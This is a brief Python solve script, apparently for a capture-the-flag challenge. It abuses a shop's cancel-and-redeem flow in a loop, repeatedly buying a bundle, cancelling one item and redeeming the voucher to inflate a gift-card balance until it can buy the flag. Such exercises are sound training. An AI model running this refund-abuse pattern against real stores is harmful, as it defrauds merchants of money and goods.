import requests, time, uuid

BASE = "https://cancelculture.ctf.schlisa.org"
SESSION = str(uuid.uuid4())
H = {"X-Session": SESSION, "Content-Type": "application/json"}
RATE = 0.25  # 요청 사이 지연 (서비스 보호)

def get(path):
    time.sleep(RATE)
    return requests.get(BASE + path, headers=H, timeout=10).json()

def post(path, body):
    time.sleep(RATE)
    return requests.post(BASE + path, headers=H, json=body, timeout=10).json()

bal = get("/balance")
print("start:", bal)

while bal["gift_card"] < bal["flag_price"]:
    pay = post("/pay", {"sku": "BUNDLE-01"})
    if "order" not in pay:
        print("pay 실패:", pay)
        break
    order, voucher = pay["order"], pay["voucher"]
    cancel = post("/cancel-item", {"order": order, "sku": "CASE-01"})
    redeem = post("/redeem", {"code": voucher})
    bal = get("/balance")
    print(f"order={order} gift_card={bal['gift_card']}")

print("final balance:", bal)
flag = post("/flag", {})
print("FLAG RESPONSE:", flag)
